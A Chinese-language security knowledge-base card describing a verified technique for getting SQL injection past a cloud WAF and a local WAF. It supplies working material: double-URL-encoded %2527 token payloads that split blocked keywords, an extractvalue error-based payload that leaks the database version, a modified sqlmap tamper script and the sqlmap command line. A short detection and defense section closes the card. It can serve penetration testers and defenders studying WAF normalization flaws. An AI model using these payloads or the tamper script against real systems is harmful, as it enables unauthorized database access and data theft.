---
id: web-generic-sqli-dual-waf-strip-token-double-urlencode-tamper
title: MySQL 双层 WAF 注入：双重 URL 编码 FUZZ 出被删空的 %XX token 拆关键字，改造 sqlmap percentage tamper 完成报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-sqli-dual-waf-strip-token-double-urlencode-tamper
tags:
- sqli
- mysql
- waf-bypass
- sqlmap
- tamper
- double-urlencode
- error-based
- jsp
- keyword-filter
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V995
  verified_at: '2026-11-21T20:03:37+08:00'
  notes: 已对照原文及19张图核对：403云防护分层、本地层拦截语、双重URL编码FUZZ删空token命中22/27/28/29/2b/2f/3b/3c/3d、%2527拆分关键字报错回显XPATH 5.7.28-log、mypercentage.py改造及sqlmap FLOOR型error-based取数均与原文一致；卡中无sources/作者/文章ID，路径合法；原文未声明受影响版本故未设versions。
url: /docs/web/generic/sqli/web-generic-sqli-dual-waf-strip-token-double-urlencode-tamper/
draft: false
kb_aliases:
- 双层 WAF 绕过
- '%2527 绕过 WAF'
- 被删空的编码字符拆分关键字
- 双 URL 编码 fuzz 过滤规则
- sqlmap percentage tamper 改造
- LIKE 替换等号
- 语法报错回显做 fuzz oracle
---

## 一句话结论

当目标同时有云 WAF 与本地 WAF（安全狗类/代码层），且本地层会把解码后的 `%XX` 序列直接删空时，可用双重 URL 编码（`%25XX`）FUZZ 出被删空的编码序列（实测 `%2527` 等），把它插到被拦截关键字的字母之间（`se%2527lect` 经解码删空后还原为 `select`），等式判断用 `LIKE` 代替 `=`，再把 sqlmap 的 `percentage.py` tamper 改成给每个字符前置 `%2527`、并把 `=` 替换为 ` LIKE `，即可让 sqlmap 全自动完成报错注入并取数。

## 原理

- **分层特征**：云 WAF 只看原始请求，拦截 `and`、`or` 与 `extractvalue`/`select` 等关键字（返回 `403 - 云防护`）；本地层（安全狗类或代码层）对 URL 解码后的参数做字符串匹配，命中 `=`、`and` 等时返回“非法操作含有=等危险字符!!!”。
- **两层各自可绕过**：`and`→`&&`（`%26%26`）、`or`→`||`（`%7C%7C`）可过云 WAF；`=`→`LIKE`（WHERE 语境下等价）可过本地层。但报错注入的函数名/`select` 仍被云 WAF 拦。
- **核心机制（匹配与删空是两趟处理）**：本地层先对被 HTTP 解码一次的参数值做黑名单匹配，然后把值里形如 `%27` 的 URL 编码序列**删为空**再交给 SQL。匹配时看到的是 `extr%27actvalue`（不含连续关键字，规则不命中），删空后拼回 `extractvalue` 进入最终 SQL——插入的 token 恰好消失，关键字被还原。
- **为什么 double URL 编码能探测到该 token**：表单 POST 会被容器自动 URL 解码一次。请求里写 `%2527`，进入参数值后是 `%27`，正是本地层删空的对象；而写 `%27` 解码后是字符 `'`，删掉的形态不同。FUZZ 时固定发 `%25<两个十六进制字符>`，若该 `%XX` 被删空，回显里的 `123<token>321` 会变成 `123321`。
- **fuzz oracle 成立的前提**：语法错误回显完整 SQL 语句与原句位置（如 `SELECT count(*) FROM gecs_consult WHERE ( ... = 'x' ddd' AND ... )` 的报错页），可把「返回体是否含 `123321`」当作「该 token 是否被删空」的布尔信号。
- **为什么 tamper 要给每个字符都前置 token**：token 最终被删空，所以任意位置插入都不改变 SQL 语义；统一前置可让 sqlmap 自动生成的任何关键字（`SELECT`、`CASE WHEN`、`FLOOR` 等）都天然带拆分，不必逐条改写 payload。

## 触发条件

- 注入参数（GET/POST/Cookie 皆可）被直接拼接进 MySQL SQL，后端为 JSP 等；报错开启或至少存在可用作 oracle 的回显差异。
- 存在两层过滤：外层云 WAF 按原始请求拦关键字；内层对解码后的参数既做黑名单匹配、又把 `%XX` 序列删空（顺序是「先匹配、后删空」）。
- 本地层拦截 `=`；`LIKE` 在注入所处的 WHERE 语境可用。
- 注入点可用报错注入（`--technique=E` 能跑通）。

## 利用步骤

1. 分层确认：裸 `'and '1'='1` 触发云 WAF 403（`403 - 云防护`）；改 `' %26%26 '1'='1` 返回 200 但响应体里出现本地层拦截语（“非法操作含有=等危险字符!!!”），说明还有第二层。
2. 语法替代：`and`→`%26%26`，`or`→`%7C%7C`，`=`→`LIKE`，先用 `x' %7C%7C '1' like '1` 验证可正常返回页面。
3. 建立 oracle：发 `x' ddd` 让 SQL 语法出错，确认响应回显完整 SQL 及出错位置。
4. 第一轮 fuzz：在 `123` 与 `321` 之间插入原始字节 `00`–`FF`（Burp Intruder Sniper + Grep-Match `123321`），无命中。
5. 第二轮 fuzz（double URL 编码）：payload 形如 `x'/**//**/%0a123%25<hex>321%0a/**//**/'1' like'1`，即先写 `%25` 再跟两字节十六进制；命中 `22 27 28 29 2b 2f 3b 3c 3d`——响应回显中出现 `123321`，说明 `%2522 %2527 %2528 %2529 %252b %252f %253b %253c %253d` 经一次解码后的 `%XX` 被本地层删空（恰是引号、括号、`+ / ; < =` 等标点黑名单）。
6. 关键字拆分验证（报错注入）：把 `%2527` 插进函数名内部，如 `extr%2527actvalue(1,conc%2527at(0x7e,(se%2527lect version())))`，报错回显 `java.sql.SQLException: XPATH syntax error: '~5.7.28-log~'`，证明拆分后的关键字被还原执行。
7. 改造 tamper：复制 sqlmap `tamper/percentage.py` 为 `mypercentage.py`，把逐字符加 `%` 改为逐字符加 `%2527`，并在返回前把 `=` 批量换成 ` LIKE `：
   ```python
   # 原：retVal += '%%%s' % payload[i]
   retVal += '%%2527%s' % payload[i]
   # 末尾追加：
   retVal = re.sub(r"\s*=\s*", " LIKE ", retVal)
   ```
8. 跑 sqlmap：`python2 sqlmap.py -r "d:\sqlmap.txt" --dbms=mysql --technique=E --tamper mypercentage`，sqlmap 判定 `(custom) POST` 参数存在 error-based 注入（FLOOR 型），自动取数。

## PoC

请求体（POST，节选）：

```
flag=1&bmsearch=&consult_title=111&gecs_system_department=x'/**//**/%0a123%2527 321%0a/**//**/'1' like'1
```

报错注入单发验证：

```
x' /**/ /**/ %0a(extr%2527actvalue(1,conc%2527at(0x7e,(se%2527lect version()))))/**//**/  -- 
```

回显：`XPATH syntax error: '~5.7.28-log~'`

自定义 tamper（`mypercentage.py`，基于 percentage.py 的最小修改）：

```python
if payload:
    retVal = ""
    i = 0
    while i < len(payload):
        if payload[i] == '%' and (i < len(payload) - 2) and payload[i + 1:i + 2] in string.hexdigits and payload[i + 2:i + 3] in string.hexdigits:
            retVal += payload[i:i + 3]
            i += 3
        elif payload[i] != ' ':
            retVal += '%%2527%s' % payload[i]
            i += 1
        else:
            retVal += payload[i]
            i += 1
    retVal = re.sub(r"\s*=\s*", " LIKE ", retVal)
    return retVal
```

## 变体与关联

- 被删空的 token 不止 `%2527`：同一轮 FUZZ 命中 9 个，可任选（`%2522` 对应双引号、`%253b` 分号等），也可混合使用；若过滤层删空的是别的前缀（如 `%2520` 空格），同样可以拿来做分隔 token。
- 与传统双写（`selselectect`）的区别：双写依赖「关键字本身被删一次」，本手法依赖「插入的编码 token 被删空」，可绕过只删标点/编码序列而不删关键字的过滤层。
- 与 `%0a` 拆分（换行留在 SQL 中）的区别：本手法的 token 在最终 SQL 中**完全消失**，不依赖 SQL 把换行当空白。
- 与 `web-generic-sqli-keyword-double-write-bypass`、`web-generic-sqli-waf-newline-keyword-split-hex`、`web-generic-sqli-five-position-delimiter-fuzz-waf-bypass`、`web-generic-sqli-sqlmap-tamper-chain-waf-bypass` 同属 WAF 绕过族，机制各不相同，可组合：先用本手法探测删空 token，再与其他分隔符 fuzz 结果搭配。
- 若本地层在「匹配前」就完成解码与删空（单趟规范化），token 拆分即失效，需退回双写或大小写/注释变形。

## 检测与防御

- **规范化顺序**：WAF 应在完全递归解码后的最终字符串上做匹配；「先匹配、后删空」的两趟处理是本手法成立的根因。对参数中出现 `%25` 后跟十六进制、且解码后仍残留 `%XX` 的请求直接告警/拦截。
- **参数化查询**是最彻底修复：拼接与过滤都无法保证安全。
- 关闭 SQL 报错回显（统一错误页），避免语法错误泄露完整语句与数据库版本，使 fuzz oracle 失效。
- 对部门编号之类参数做白名单/类型强校验（如仅允许数字 ID），从入口消灭注入面。
- 日志检测：短时间同一参数大量 550/报错响应、请求体含 `%2527`/`%25XX` 密集序列、`LIKE` 出现在值中而非常规查询，均可作为告警特征。
